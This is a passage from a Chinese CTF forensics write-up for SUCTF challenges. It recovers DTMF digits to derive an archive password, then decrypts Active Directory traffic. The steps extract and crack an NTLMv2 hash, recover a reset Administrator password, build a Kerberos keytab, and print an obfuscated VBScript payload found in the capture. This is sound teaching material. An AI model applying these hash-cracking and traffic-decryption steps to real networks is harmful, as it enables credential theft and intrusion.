但是现在我们还是找不到 DTMF 的内容(根据 hint 的内容就是新密码就是 DTMF + SIP 解出的常用密码)
然后再次尝试到 a8sNIWscKZ+6YPAWoD54xINqumzHr3XYaJz8b8DP 密钥的时候再次得到 DTMF 数据，然后直接 rtpevent 筛选一下

得到 DTMF 的按键为 58912598719870574 所以 flag.7z 的密码为 hash(58912598719870574verde351971)

| 1 2 |

```
1

2
```

| └─$ echo "58912598719870574verde351971" | sha256sum 5c0b1d057aa7d5e9f7b2b10387f58540e2a6f9fc82ccb5d5f3cb2915aa0d1f77 |

```
└─$ 
echo
 
"58912598719870574verde351971"
 
|
 sha256sum

5c0b1d057aa7d5e9f7b2b10387f58540e2a6f9fc82ccb5d5f3cb2915aa0d1f77
```

解密压缩包得到 flag 为SUCTF{51d7901e-3ff2-4bd7-9684-2b307a2cd8e9}

### SU_AD

出题人 wp https://kcno7cq8euks.feishu.cn/wiki/PKx0w2LrtiVo99k3tEDc0xBnnre

本题在 zeroc 师傅的指点下复现,原始 wp 地址

https://jk64eb0pjs.feishu.cn/docx/O6OUd1iSro8XcpxlpDAc0si5n5e

这题考点就是需要解密三种流量:(我在一开始写的时候就卡在了第一个没找到东西就没继续了)

SharpADWS 的流量（包裹在 NMF 中的 GSS-API 流量）

SMB2 （通过 Kerberos 申请 CIFS 的票据）

DCERPC

根据这个信息检索到这个文章

https://tipi-hack.github.io/2023/01/22/insomnihack-teaser-autopsy.html#the-dcerpc-decryption-problem

第一个是使用 NTLM 验证的,跟之前谍影重重系列的一样,这里丢个链接不赘述了

https://malwarelab.eu/posts/tryhackme-smb-decryption/

| 1 2 3 4 5 6 7 8 9 10 11 12 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12
```

| ┌── ( z3n1th㉿CTF ) - [ ~/Desktop/1 ] └─$ tshark -n -r SU_AD-new.pcapng -Y 'ntlmssp.messagetype == 0x00000003' -T fields -e ntlmssp.auth.username -e ntlmssp.auth.domain -e ntlmssp.ntlmv2_response.ntproofstr -e ntlmssp.auth.ntresponse sk sk.com 0233f3f42302daa392aee9bb52a6887c 0233f3f42302daa392aee9bb52a6887c01010000000000003c313dc4b762db01592cc51070da966d000000000200040053004b00010004004400430004000c0073006b002e0063006f006d0003001200440043002e0073006b002e0063006f006d0005000c0073006b002e0063006f006d00070008003c313dc4b762db0106000400020000000800300030000000000000000100000000200000a6b014bf8a1f09368502041ded7fceb82c8ed41c09c2d199ee04b8421f0b0e9c0a001000000000000000000000000000000000000900160068006f00730074002f0073006b002e0063006f006d000000000000000000 sk sk.com 3d83dd54cff0f77715b97e7ae985813f 3d83dd54cff0f77715b97e7ae985813f01010000000000002d2c49c4b762db014a8fd14f8291865d000000000200040053004b00010004004400430004000c0073006b002e0063006f006d0003001200440043002e0073006b002e0063006f006d0005000c0073006b002e0063006f006d00070008002d2c49c4b762db0106000400020000000800300030000000000000000100000000200000a6b014bf8a1f09368502041ded7fceb82c8ed41c09c2d199ee04b8421f0b0e9c0a001000000000000000000000000000000000000900160068006f00730074002f0073006b002e0063006f006d000000000000000000 ┌── ( z3n1th㉿CTF ) - [ ~/Desktop/1 ] └─$ tshark -n -r SU_AD-new.pcapng -Y 'ntlmssp.messagetype == 0x00000002' -T fields -e ntlmssp.ntlmserverchallenge a780092344838bb2 b7325db726cdddbe sk::sk.com:b7325db726cdddbe:3d83dd54cff0f77715b97e7ae985813f:01010000000000002d2c49c4b762db014a8fd14f8291865d000000000200040053004b00010004004400430004000c0073006b002e0063006f006d0003001200440043002e0073006b002e0063006f006d0005000c0073006b002e0063006f006d00070008002d2c49c4b762db0106000400020000000800300030000000000000000100000000200000a6b014bf8a1f09368502041ded7fceb82c8ed41c09c2d199ee04b8421f0b0e9c0a001000000000000000000000000000000000000900160068006f00730074002f0073006b002e0063006f006d000000000000000000:Eminem01 |

```
┌──
(
z3n1th㉿CTF
)
-
[
~/Desktop/1
]

└─$ tshark -n -r SU_AD-new.pcapng -Y 
'ntlmssp.messagetype == 0x00000003'
 -T fields -e ntlmssp.auth.username -e ntlmssp.auth.domain -e ntlmssp.ntlmv2_response.ntproofstr -e ntlmssp.auth.ntresponse 

sk sk.com 0233f3f42302daa392aee9bb52a6887c 0233f3f42302daa392aee9bb52a6887c01010000000000003c313dc4b762db01592cc51070da966d000000000200040053004b00010004004400430004000c0073006b002e0063006f006d0003001200440043002e0073006b002e0063006f006d0005000c0073006b002e0063006f006d00070008003c313dc4b762db0106000400020000000800300030000000000000000100000000200000a6b014bf8a1f09368502041ded7fceb82c8ed41c09c2d199ee04b8421f0b0e9c0a001000000000000000000000000000000000000900160068006f00730074002f0073006b002e0063006f006d000000000000000000

sk sk.com 3d83dd54cff0f77715b97e7ae985813f 3d83dd54cff0f77715b97e7ae985813f01010000000000002d2c49c4b762db014a8fd14f8291865d000000000200040053004b00010004004400430004000c0073006b002e0063006f006d0003001200440043002e0073006b002e0063006f006d0005000c0073006b002e0063006f006d00070008002d2c49c4b762db0106000400020000000800300030000000000000000100000000200000a6b014bf8a1f09368502041ded7fceb82c8ed41c09c2d199ee04b8421f0b0e9c0a001000000000000000000000000000000000000900160068006f00730074002f0073006b002e0063006f006d000000000000000000

 

┌──
(
z3n1th㉿CTF
)
-
[
~/Desktop/1
]

└─$ tshark -n -r SU_AD-new.pcapng -Y 
'ntlmssp.messagetype == 0x00000002'
 -T fields -e ntlmssp.ntlmserverchallenge 

a780092344838bb2

b7325db726cdddbe

sk::sk.com:b7325db726cdddbe:3d83dd54cff0f77715b97e7ae985813f:01010000000000002d2c49c4b762db014a8fd14f8291865d000000000200040053004b00010004004400430004000c0073006b002e0063006f006d0003001200440043002e0073006b002e0063006f006d0005000c0073006b002e0063006f006d00070008002d2c49c4b762db0106000400020000000800300030000000000000000100000000200000a6b014bf8a1f09368502041ded7fceb82c8ed41c09c2d199ee04b8421f0b0e9c0a001000000000000000000000000000000000000900160068006f00730074002f0073006b002e0063006f006d000000000000000000:Eminem01
```

爆破完 hash 后得到密码为 Eminem01 ,将其导入 NTLMSSP 流量进行解析(这里需要细看),这里重点是
包裹在 NMF 中的 GSS-API 流量,然后其实要仔细看才能发现我们导入密码后的流量其实是是有解密后的数据的

然后我们去找最后一个 GSS-API 的流量可以看出来这里是用 DACL 在强制修改 Administrator 的密码,可以看下面链接的编码规则,可以知道修改后的密码: 1202)78M5CcE=+!2

https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/6e803168-f140-4d23-b2d3-c3a8ab5917d2

那这里就拿到了 Administrator 的凭证了,这里后续 Kerberos 认证都是使用 Administrator 用户进行认证的。那么制作 Administrator 用户的 keytab 即可进行解密(需要注意 用户名大小写 ),可以用这个工具

https://github.com/TheRealAdamBurford/Create-KeyTab

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17
```

| ( py38 ) PS E: \ Penertrate \ Create-KeyTab -master > .\ Create-KeyTab . ps1 位于命令管道位置 1 的 cmdlet Create-KeyTab . ps1 请为以下参数提供值 : ( 请键入 !? 以查看帮助 。 ) Realm : SK . COM Principal : Administrator Enter Password : **************** AES256 : 42711A4835DDF78BCA7D46CA4A9AAE640DF23CB34E4BCB39C3BB23B699BDDF8C Principal Type : KRB5_NT_PRINCIPAL Realm : SK . COM User Name : Administrator SALT : SK . COMAdministrator Keytab File : E: \ Penertrate \ Create-KeyTab -master \ login . keytab Append File : False Press Enter to Write KeyTab File / Ctrl + C to quit ... |

```
(
py38
)
 
PS 
E:
\
Penertrate
\
Create-KeyTab
-master
>
 
.\
Create-KeyTab
.
ps1

位于命令管道位置
 
1
 
的
 
cmdlet
 
Create-KeyTab
.
ps1

请为以下参数提供值
:

(
请键入
 
!?
 
以查看帮助
。
)

Realm
:
 
SK
.
COM

Principal
:
 
Administrator

Enter
 
Password
:
 
****************

AES256
:
 
42711A4835DDF78BCA7D46CA4A9AAE640DF23CB34E4BCB39C3BB23B699BDDF8C

Principal
 
Type
:
 
KRB5_NT_PRINCIPAL

 
Realm
:
 
SK
.
COM

 
User
 
Name
:
 
Administrator

 
SALT
:
 
SK
.
COMAdministrator

 
Keytab
 
File
:
 
E:
\
Penertrate
\
Create-KeyTab
-master
\
login
.
keytab

 
Append
 
File
:
 
False

Press
 
Enter
 
to
 
Write 
KeyTab
 
File
 
/
Ctrl
+
C
 
to
 
quit
...
```

然后这里将 keytab 文件导入 Wireshark 即可解密 DCERPC 的流量

可以看到 DCERPC 流量中有 VBScript 和一个提示的 7z 的加密

| 1 |

```
1
```

| DoNaFtMEcvwZjsLwgweGiomyhR = 58956/867*876960/8352*780331/7159*-5621+5653*407088/4112*2236-2125*6324-6215*-6084+6193*2331-2234*3955-3845*369100/3691*82060/8206*3066-2967*992562/8942*7405-7296*-9496+9605*104663/1079*864380/7858*-138+238*-9311+9343*7213-7152*5500-5468*9407-9341*1504-1407*283130/2462*5210-5109*6457-6403*-614+666*307847/3709*-9292+9408*10010-9896*601965/5733*-1277+1387*3271-3168*-9171+9239*385012/3812*-225+324*-6249+6360*9350-9250*182103/1803*630-590*18054/531*5786-5705*9110-8988*252448/2254*8335-8236*-6414+6500*99750/1995*472176/4372*43407/371*5982-5892*383897/5407*7391-7334*-6472+6523*-8257+8356*349174/7126*7964-7845*-8544+8595*1582-1481*1863-1758*-8424+8477*613656/5682*900415/8915*254890/3590*3209-3124*8519-8416*5697-5596*4583-4516*-6134+6199*-479+595*735372/7428*113245/1595*5319-5262*596000/7450*-3712+3793*448320/9340*9382-9300*8415-8338*-9508+9597*928898/8522*441612/3807*387806/3998*460570/5830*-2043+2128*373-324*353808/7371*378000/3780*-2309+2393*704435/7915*474861/9311*367659/4539*-1607+1694*1866-1746*3728-3675*4839-4742*172312/2534*484640/4660*305270/6230*-129+210*-7307+7394*-4982+5052*583833/8223*179363/2161*95256/1323*980869/9167*17950/359*-2654+2737*238464/4968*445342/5431*-1840+1962*339714/4194*-1637+1687*237540/3210*-3141+3213*4955-4882*360058/5374*9612-9563*-8710+8763*5383-5310*438771/6359*314391/4083*-796+850*570592/6484*656-586*9557-9457*890-778*505484/5158*-4292+4401*600568/7324*-1913+2031*-7904+8004*-4839+4890*-7085+7163*5718-5619*891450/9905*724305/6645*2381-2261*8374-8270*375210/4169*257367/2127*271201/5117*6070-6016*2079-1982*-9085+9173*3837-3772*9673-9612*6442-6408*299177/7297*2894-2884*66160/6616*890-817*8985-8883*5152-5120*290920/4156*210210/2002*-1182+1290*8837-8736*153387/2223*-3979+4099*825090/7858*-2833+2948*-8273+8389*-7851+7966*9366-9326*-9456+9490*452317/6751*496364/8558*169740/1845*148509/1707*1303-1198*926-816*226600/2266*884-773*-4549+4668*-7851+7966*100832/1096*300468/3577*8301-8200*859029/7881*-7420+7532*-8734+8826*160055/1345*4123-4018*-1520+1630*300400/3004*2180-2069*1198-1079*3402-3287*406440/9032*-5733+5844*689920/7040*-6649+6755*863348/8548*8252-8153*2551-2435*8557-8512*5089-5033*6152-6051*-311+365*8234-8133*-3461+3518*357408/3504*397040/7090*442035/4465*-2585+2630*377450/7549*-1003+1051*858432/8416*578646/5673*2210-2165*-3894+3946*-330+432*9080-9025*2268-2170*323550/7190*106134/1862*405426/8274*884834/9122*-4869+4923*-4453+4498*49827/977*-4391+4439*-1071+1169*1406-1309*455800/9116*-9560+9662*304289/3137*-1087+1135*-7448+7504*4493-4392*1468-1419*300700/3100*232438/5053*497340/4605*-5105+5216*482-379*-3616+3650*-5700+5741*9908-9876*668892/7963*772096/7424*595294/5894*-9530+9640*16060/1606*232352/7261*1149-1117*109728/3429*8742-8710*5057-4952*798820/7262*1011-899*-2602+2719*-9774+9890*452270/6461*3995-3890*6715-6607*9239-9138*214048/6689*-1641+1702*94720/2960*163778/4817*- |

```
DoNaFtMEcvwZjsLwgweGiomyhR = 58956/867*876960/8352*780331/7159*-5621+5653*407088/4112*2236-2125*6324-6215*-6084+6193*2331-2234*3955-3845*369100/3691*82060/8206*3066-2967*992562/8942*7405-7296*-9496+9605*104663/1079*864380/7858*-138+238*-9311+9343*7213-7152*5500-5468*9407-9341*1504-1407*283130/2462*5210-5109*6457-6403*-614+666*307847/3709*-9292+9408*10010-9896*601965/5733*-1277+1387*3271-3168*-9171+9239*385012/3812*-225+324*-6249+6360*9350-9250*182103/1803*630-590*18054/531*5786-5705*9110-8988*252448/2254*8335-8236*-6414+6500*99750/1995*472176/4372*43407/371*5982-5892*383897/5407*7391-7334*-6472+6523*-8257+8356*349174/7126*7964-7845*-8544+8595*1582-1481*1863-1758*-8424+8477*613656/5682*900415/8915*254890/3590*3209-3124*8519-8416*5697-5596*4583-4516*-6134+6199*-479+595*735372/7428*113245/1595*5319-5262*596000/7450*-3712+3793*448320/9340*9382-9300*8415-8338*-9508+9597*928898/8522*441612/3807*387806/3998*460570/5830*-2043+2128*373-324*353808/7371*378000/3780*-2309+2393*704435/7915*474861/9311*367659/4539*-1607+1694*1866-1746*3728-3675*4839-4742*172312/2534*484640/4660*305270/6230*-129+210*-7307+7394*-4982+5052*583833/8223*179363/2161*95256/1323*980869/9167*17950/359*-2654+2737*238464/4968*445342/5431*-1840+1962*339714/4194*-1637+1687*237540/3210*-3141+3213*4955-4882*360058/5374*9612-9563*-8710+8763*5383-5310*438771/6359*314391/4083*-796+850*570592/6484*656-586*9557-9457*890-778*505484/5158*-4292+4401*600568/7324*-1913+2031*-7904+8004*-4839+4890*-7085+7163*5718-5619*891450/9905*724305/6645*2381-2261*8374-8270*375210/4169*257367/2127*271201/5117*6070-6016*2079-1982*-9085+9173*3837-3772*9673-9612*6442-6408*299177/7297*2894-2884*66160/6616*890-817*8985-8883*5152-5120*290920/4156*210210/2002*-1182+1290*8837-8736*153387/2223*-3979+4099*825090/7858*-2833+2948*-8273+8389*-7851+7966*9366-9326*-9456+9490*452317/6751*496364/8558*169740/1845*148509/1707*1303-1198*926-816*226600/2266*884-773*-4549+4668*-7851+7966*100832/1096*300468/3577*8301-8200*859029/7881*-7420+7532*-8734+8826*160055/1345*4123-4018*-1520+1630*300400/3004*2180-2069*1198-1079*3402-3287*406440/9032*-5733+5844*689920/7040*-6649+6755*863348/8548*8252-8153*2551-2435*8557-8512*5089-5033*6152-6051*-311+365*8234-8133*-3461+3518*357408/3504*397040/7090*442035/4465*-2585+2630*377450/7549*-1003+1051*858432/8416*578646/5673*2210-2165*-3894+3946*-330+432*9080-9025*2268-2170*323550/7190*106134/1862*405426/8274*884834/9122*-4869+4923*-4453+4498*49827/977*-4391+4439*-1071+1169*1406-1309*455800/9116*-9560+9662*304289/3137*-1087+1135*-7448+7504*4493-4392*1468-1419*300700/3100*232438/5053*497340/4605*-5105+5216*482-379*-3616+3650*-5700+5741*9908-9876*668892/7963*772096/7424*595294/5894*-9530+9640*16060/1606*232352/7261*1149-1117*109728/3429*8742-8710*5057-4952*798820/7262*1011-899*-2602+2719*-9774+9890*452270/6461*3995-3890*6715-6607*9239-9138*214048/6689*-1641+1702*94720/2960*163778/4817*-
```

这里可以用如下的脚本来解混淆出原本的内容

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15
```

| # 假设初始化的字符串 DgtsBdJtEpjIlKMcvpKuMkflhSPGhjk = "1322-1254*-2839+2944*5205-5096*-5071+5103*386496/3904*-5710+5821*763109/7001*-2581+2690*-9888+9985*-619+729*-3776+3876*-9158+9168*-255+354*370-259*-1522+1631*576719/5291*5191-5094*703230/6393*3203-3103*-3916+3948*240889/3949*75488/2359*-9089+9155*-3906+4003*238740/2076*5177-5076*-4429+4483*433836/8343*-7329+7412*514-398*-1511+1625*5522-5417*-1901+2011*832549/8083*4443-4375*617312/6112*-1231+1330*-8360+8471*211000/2110*4201-4100*1463-1423*240448/7072*-6456+6537*1159610/9505*-8195+8307*-1379+1478*10033-9947*281150/5623*-3541+3649*2091-1974*449010/4989*120771/1701*-6781+6838*3721-3670*-5900+5999*9003-8954*944503/7937*434214/8514*232401/2301*948-843*-2263+2316*-8909+9017*4969-4868*3547-3476*276930/3258*8333-8230*-2017+2118*-2956+3023*9853-9788*97556/841*594-495*-4244+4315*130701/2293*2896-2816*-6725+6806*-1818+1866*379086/4623*3649-3572*3116-3027*5138-5029*9815-9699*655235/6755*556555/7045*-417+502*1302-1253*4819-4771*920-820*-169+253*755343/8487*3679-3628*-6666+6747*-2592+2679*421320/3511*84853/1601*7924-7827*475728/6996*-3396+3500*375046/7654*4984-4903*149031/1713*201-131*319074/4494*-3731+3814*-7488+7560*275097/2571*-476+526*-4984+5067*-5917+5965*1406-1324*-9048+9170*-2940+3021*-804+854*709290/9585*358704/4982*5549-5476*578143/8629*-7490+7539*254506/4802*943-870*2823-2754*239393/3109*-7435+7489*108240/1230*-5762+5832*141200/1412*8701-8589*-4077+4175*-4559+4668*-7848+7930*-9676+9794*546600/5466*1234-1183*9555-9477*655479/6621*1098-1008*4977-4868*-8420+8540*5282-5178*360360/4004*904838/7478*474986/8962*385452/7138*-7075+7172*286352/3254*7588-7523*3009-2948*7832-7798*3140-3099*-8390+8400*73360/7336*-6545+6618*-9505+9607*4675-4643*-2049+2119*333-228*-3237+3345*246743/2443*440358/6382*5653-5533*-2423+2528*899185/7819*3999-3883*6821-6706*-9519+9559*-5853+5887*3449-3382*-3828+3886*908500/9875*5569-5482*8375-8270*-8854+8964*159000/1590*3185-3074*8204-8085*-7431+7546*107456/1168*2254-2170*536108/5308*-5823+5932*4636-4524*860108/9349*-8252+8371*5657-5552*-3715+3825*5148-5048*739815/6665*969731/8149*4367-4252*8235/183*3304-3193*4912-4814*-8148+8254*-2297+2398*7249-7150*218-102*-4409+4454*396016/7472*257140/4945*4428-4379*-7031+7132*-586+643*4833-4735*2093-2045*3267-3215*431100/9580*-8242+8340*190005/3585*-7641+7698*-6291+6389*162495/3611*309504/5952*1272-1223*1028-976*-9088+9140*3204-3159*802578/8274*5030-4928*3475-3418*805-707*-8804+8849*51116/983*4934-4834*534655/9721*-6630+6727*-2785+2835*184360/3352*248038/2531*-1788+1886*-1560+1609*-7513+7570*5148-5046*4654-4606*3752-3706*-112+220*776778/6998*707713/6871*9085-9051*-1208+1249*9031-8999*2062-1978*7030-6926*7138-7037*1974-1864*80420/8042*168928/5279*-1901+1933*5362-5330*8738-8706*-8391+8496*5861-5751*-2504+2616*-5762+5879*100920/870*85890/1227*-2044+2149*9678-9570*160287/1587*-5942+5974*3536-3475*-519+551*47362/1393*-4380+4447*-5000+5058*4782-4690*-6540+6627*-2869+2974*656260/5966*7778-7678*767343/6913*-9583+9702*3341-3226*97704/1062*178332/2123*403091/3991*-6156+6265*6510-6398*2408-2316*2182-2063*-5125+5230*1300-1190*-8017+8117*-2150+2261*-7910+8029*-9864+9979*9663-9618*1374-1263*394-296*-9577+9683*-90+191*-5943+6042*-9027+9143*209385/4653*3008-2955*4611-4559*2794-2745*1158-1057*4604-4547*763-665*35904/748*7055-7003*3822-3777*8010-7912*8509-8456*-386+443*5493-5395*324765/7217*-5777+5829*192521/3929*107744/2072*1291-1239*94275/2095*-7858+7955*3627-3525*-3175+3232*806050/8225*2123-2078*411216/7908*-4774+4874*8920-8865*-7789+7886*6721-6671*8130-8075*861518/8791*5307-5209*165718/3382*591-534*-3761+3863*6660-6612*344080/7480*7457-7349*361749/3259*-8537+8640*68510/2015*60570/6057*-2742+2774*9928-9896*122752/3836*297216/9288*2808-2725*-8357+8458*1070100/9225*4396-4364*212100/2020*556600/5060*243688/2936*-8091+8207*-5360+5474*526513/5213*9930-9833*867095/7955*5209-5177*-8792+8853*1369-1337*-4590+4657*-3342+3456*3033-2932*1557-1460*-5543+5659*211393/2093*-2879+2958*1632-1534*1413-1307*786083/7783*835362/8438*1049684/9049*99120/2478*251192/7388*277420/4268*6419-6351*-4323+4402*-5551+5619*-1954+2020*120336/2616*-6409+6492*-4265+4381*-4732+4846*-4736+4837*3816-3719*2064-1955*297092/8738*4813-4772*-450+460*60448/1889*-5092+5124*8365-8333*267872/8371*263655/2511*-1119+1229*-7337+7420*6749-6633*4084-3970*-2433+2534*615659/6347*8462-8353*392380/8530*4317-4238*455840/4070*1377-1276*9467-9357*67070/6707*-6460+6492*74208/2319*1326-1294*126656/3958*-727+832*-2056+2166*774888/9336*-8534+8650*-8533+8647*9641-9540*4901-4804*908297/8333*-5723+5769*7304-7188*-9294+9415*865-753*-7948+8049*-7573+7634*-2203+2235*-6455+6504*4283-4251*6447-6408*-4723+4807*118943/983*-7850+7962*3079-2978*-4930+4996*-8495+8600*-4270+4380*729925/7525*704406/6179*-8304+8425*63320/6332*1529-1497*105184/3287*7082-7050*-4329+4361*7916-7811*-7442+7552*5535-5452*4378-4262*1782-1668*4848-4747*-3902+3999*3402-3293*-5323+5369*5859-5783*1072038/9658*470353/4849*504300/5043*1409-1339*-3084+3198*1287-1176*5243-5134*82740/1182*885465/8433*4788-4680*2907-2806*-2439+2479*7228-7123*-2532+2642*-4205+4317*-6316+6433*-3308+3424*-4038+4108*6682-6577*-5218+5326*-6588+6689*41820/1020*-9818+9828*-1003+1035*42048/1314*-5145+5177*1420-1388*1094400/9600*7362-7261*-339+436*8086-7986*-6011+6077*394339/3259*178988/1543*411-310*-3095+3210*4324-4292*209291/3431*-2985+3017*-3106+3211*359370/3267*-3444+3527*-4462+4578*711018/6237*22624/224*-9703+9800*7981-7872*-3226+3272*7701-7619*2851-2750*4788-4691*-6018+6118*100400/2510*-114+155*8708-8698*-2004+2014*81952/2561*210592/6581*1037-1005*-4031+4063*9854-9771*-3189+3290*4835-4719*5733-5701*639138/5758*7054-6966*6853-6776*314108/4133*5493-5461*600057/9837*-629+661*2127-2060*582426/5109*-7454+7555*7863-7766*1004444/8659*-9027+9128*395-316*930216/9492*6265-6159*2276-2175*1875-1776*-8890+9006*-667+707*6612-6578*-7442+7519*6680-6565*710760/5923*152164/1396*785268/7271*-4294+4344*1336-1290*488852/7189*535146/6774*-627+704*9741-9673*5527-5416*2739-2640*757458/6474*-382+491*454904/4504*958650/8715*-7529+7645*2050-2016*-6051+6092*3178-3168*-9548+9580*-218+250*-342+374*8373-8341*626152/7544*-6920+7021*37700/325*310144/9692*-8344+8455*776412/9954*4791-4680*5907-5807*-8393+8494*295872/9246*-8929+8990*5279-5247*7941-7830*221-133*2504-2427*667280/8780*446936/9716*131923/1969*465576/4084*5460-5359*3550-3453*7276-7160*3610-3509*-6269+6338*-8038+8146*-6289+6390*370382/3398*-2785+2886*-2483+2593*3697-3581*181560/4539*-9335+9369*-6042+6140*483448/4984*-37+152*5958-5857*-9073+9127*-4533+4585*194990/5735*223040/5440*5156-5146*-9495+9527*9887-9855*240672/7521*-6408+6440*-4928+5039*-6793+6871*2197-2086*-1367+1467*98172/972*4441-4395*660600/6606*7576-7479*5517-5401*2726-2629*-3982+4066*8131-8010*5746-5634*-5473+5574*-633+665*-1872+1933*25376/793*7748-7714*455994/4653*1604-1499*7905-7795*8361-8315*-6837+6935*877753/9049*838120/7288*2915-2814*4616-4562*6632-6580*47532/1398*6993-6983*236544/7392*-1504+1536*-5067+5099*9152-9120*1017759/9169*257088/3296*754245/6795*-1826+1926*6605-6504*-5077+5123*1059190/9629*-8313+8424*655700/6557*480760/4760*335160/3990*480975/3975*-7257+7369*7772-7671*1416-1316*7112-7026*5694-5597*2675-2567*-9157+9274*634179/6279*242624/7582*129137/2117*-4294+4326*2935-2821*-8171+8272*-8456+8553*-3769+3869*366564/5554*-631+752*1075204/9269*-2094+2195*-1195+1310*9019-9009*-3477+3509*8147-8115*288640/9020*764-732*-2215+2281*562406/5798*314870/2738*9824-9723*311094/5761*3861-3809*233013/3377*-9186+9296*-8251+8350*116550/1050*-6371+6471*5430-5329*302272/9446*-4026+4087*-7898+7930*-9488+9599*3202-3124*-1799+1910*-1494+1594*217251/2151*8044-7998*-8483+8599*8993-8892*-7996+8116*-4167+4283*6270-6260*-6512+6544*6156-6124*5469-5437*251904/7872*12000/1200*-5781+5813*285952/8936*-2876+2908*1733-1701*145360/1840*-2856+2966*1685-1653*-4742+4811*1665-1551*565896/4964*-2868+2979*107502/943*-3957+3989*2281-2199*3570-3469*409860/3564*76401/653*1640-1531*479952/4752*145248/4539*6142-6064*-895+996*-3468+3588*8884-8768*1133-1123*1903-1871*81824/2557*166080/5190*9886-9854*741605/8935*1158-1057*423284/3649*7867-7835*1102-991*5929-5831*5918-5812*498288/5932*590547/5847*1074905/9347*749708/6463*51012/654*-8642+8743*-1113+1232*16863/231*233970/2127*7151-7036*775460/6685*-1499+1531*-4891+4952*-459+491*46434/654*191900/1900*5709-5593*3818-3739*671790/6855*631124/5954*281891/2791*-9802+9901*9073-8957*6084-6044*37672/1108*-9044+9131*-5913+6018*-9880+9990*995-886*-138+241*-2776+2885*-177+293*249090/2166*10024-9966*946656/8304*-1435+1546*730-619*3667-3551*2328-2236*8882-8815*430185/4097*-6678+6787*758622/6429*-4338+4388*130442/2249*6874-6787*-8067+8172*-6245+6355*5938-5887*-3476+3526*6966-6871*6671-6592*6909-6826*-7423+7505*-5803+5904*5434-5335*-2705+2816*363086/3077*550248/5448*9929-9815*-4837+4958*-3877+3944*-5648+5759*-6048+6158*6200-6098*6736-6631*583-480*448695/3835*-6211+6325*518368/5344*6012-5896*144900/1380*-8960+9071*372350/3385*-4800+4868*676187/6971*714096/6156*296626/3058*35640/540*797825/8225*661320/6680*-5883+5990*-5823+5940*3736-3624*-2643+2689*543370/8110*837330/7345*899102/8902*354729/3657*799-683*7131-7026*-5114+5225*-2353+2463*480189/7167*-3562+3670*-6095+6192*-2939+3054*-3262+3377*451386/5787*-7070+7167*1058499/9711*-2854+2955*228-167*6338-6304*280602/8253*745683/7383*8736-8688*4335-4238*31005/585*92259/1809*-2947+3048*-9144+9246*-1853+1955*210285/4673*-5873+5928*-2164+2261*-2569+2667*865200/8652*6716-6671*6234-6182*1131-1030*-514+571*-8371+8472*7782-7737*8576-8478*49356/914*-925+1026*379700/3797*-6533+6578*-1708+1806*7114-7016*3847-3793*8161-8109*9464-9363*934886/9638*-7065+7114*111475/2275*364368/7591*-4655+4752*1116-1062*4141-4090*-7979+8013*1860-1826*600-566*5849-5808*7461-7451*-2298+2330*10176/318*154720/4835*6520-6488*9485-9412*-5971+6073*102432/3201*9869-9800*8349-8235*3881-3767*-4446+4492*-2189+2267*-255+372*7109-7000*565754/5773*740330/7330*-3272+3386*7355-7323*459120/7652*49972/806*6870-6838*168240/3505*6267-6235*2789-2705*127712/1228*317342/3142*9741-9631*97220/9722*201600/6300*48736/1523*9447-9415*6997-6965*-4287+4319*-6915+6947*130336/4073*-2301+2333*8153-8084*9767-9653*805410/7065*7590/165*-2312+2379*327-219*-7390+7491*9564-9467*-7448+7562*11340/1134*300608/9394*228096/7128*6223-6191*-7767+7799*7278-7246*-1915+1947*-7358+7390*-815+847*9856-9737*-382+480*372084/3684*-6414+6523*159594/2382*7921-7816*-8097+8206*-9850+9966*-771+892*4591-4479*2890-2789*8302-8219*-8981+9097*174876/1534*5377-5272*477840/4344*8353-8250*-9312+9344*241621/3961*-5831+5863*4700-4644*5691-5681*3684-3652*-4280+4312*4633-4601*140608/4394*-7763+7795*4526-4494*52160/1630*-9206+9238*585648/7056*4505-4404*-2283+2399*75776/2368*857475/7725*436982/4459*2607-2501*7595-7528*-79+187*-2744+2841*-4947+5062*4433-4318*-6851+6883*-5616+5677*188384/5887*7373-7302*840724/8324*-2268+2384*552763/6997*289492/2954*-4280+4386*8850-8749*6278-6179*5155-5039*142360/3559*-4169+4203*3560-3473*2471-2366*727760/6616*-3860+3969*-5762+5865*652910/5990*297888/2568*1123-1008*570662/9839*666558/5847*133755/1205*220113/1983*7650-7534*9288-9196*-8764+8863*333165/3173*553393/5077*464212/3934*362550/7251*52896/912*-1493+1580*8453-8348*5072-4962*189618/3718*466700/9334*-7046+7141*263070/3330*-2602+2685*457642/5581*-4557+4658*877833/8867*4494-4383*7927-7809*-6715+6816*1033410/9065*-8768+8889*512349/7647*459540/4140*-4147+4257*1142-1040*650160/6192*403966/3922*1361-1244*6501-6387*328539/3387*556104/4794*144375/1375*-7727+7838*-6654+6764*-4459+4527*575-478*-5587+5703*28033/289*3849-3783*-7726+7823*3243-3144*7901-7794*-9141+9258*-8387+8499*53142/1563*133578/3258*-9268+9278*3514-3482*2549-2517*5582-5550*-382+414*101632/3176*-548+580*217120/6785*66976/2093*574360/6920*874660/8660*549840/4740*6784/212*688866/6206*7561-7463*-9857+9963*7071-6998*391710/3561*4332-4217*3572-3456*649124/6692*2081-1971*9166-9067*9135-9034*258304/8072*7769-7708*-1067+1099*2116-2005*-273+371*7779-7673*-4164+4231*7946-7838*-2537+2634*1117915/9721*251390/2186*7242-7196*996820/8668*5172-5060*-9107+9204*3057-2938*930160/8456*6950-6845*-9274+9384*-1652+1767*1064764/9179*-9744+9841*824670/7497*845658/8542*525705/5205*130910/1378*93920/9392*-2703+2735*235200/7350*3579-3547*4645-4613*323-291*-8859+8891*-6470+6502*85216/2663*427017/3847*5326-5228*-4455+4561*-8963+9036*432300/3930*6734-6619*54520/470*-5806+5903*-2724+2834*584892/5908*130593/1293*309-263*575195/8585*1044240/9160*-7091+7192*839050/8650*-1860+1976*8089-7984*4874-4763*-2636+2746*398047/5941*931932/8629*953-856*378005/3287*-7024+7139*9164-9086*303513/3129*-167+276*-7512+7613*-560+592*-488+549*-6278+6310*-6968+7002*-1515+1616*383040/7980*4882-4785*-7969+8022*-6160+6211*4974-4873*98022/961*113526/1113*253530/5634*5849-5794*720904/7432*1575-1477*453700/4537*-1236+1281*-1103+1155*-8070+8171*62130/1090*960308/9508*-1774+1819*776552/7924*30974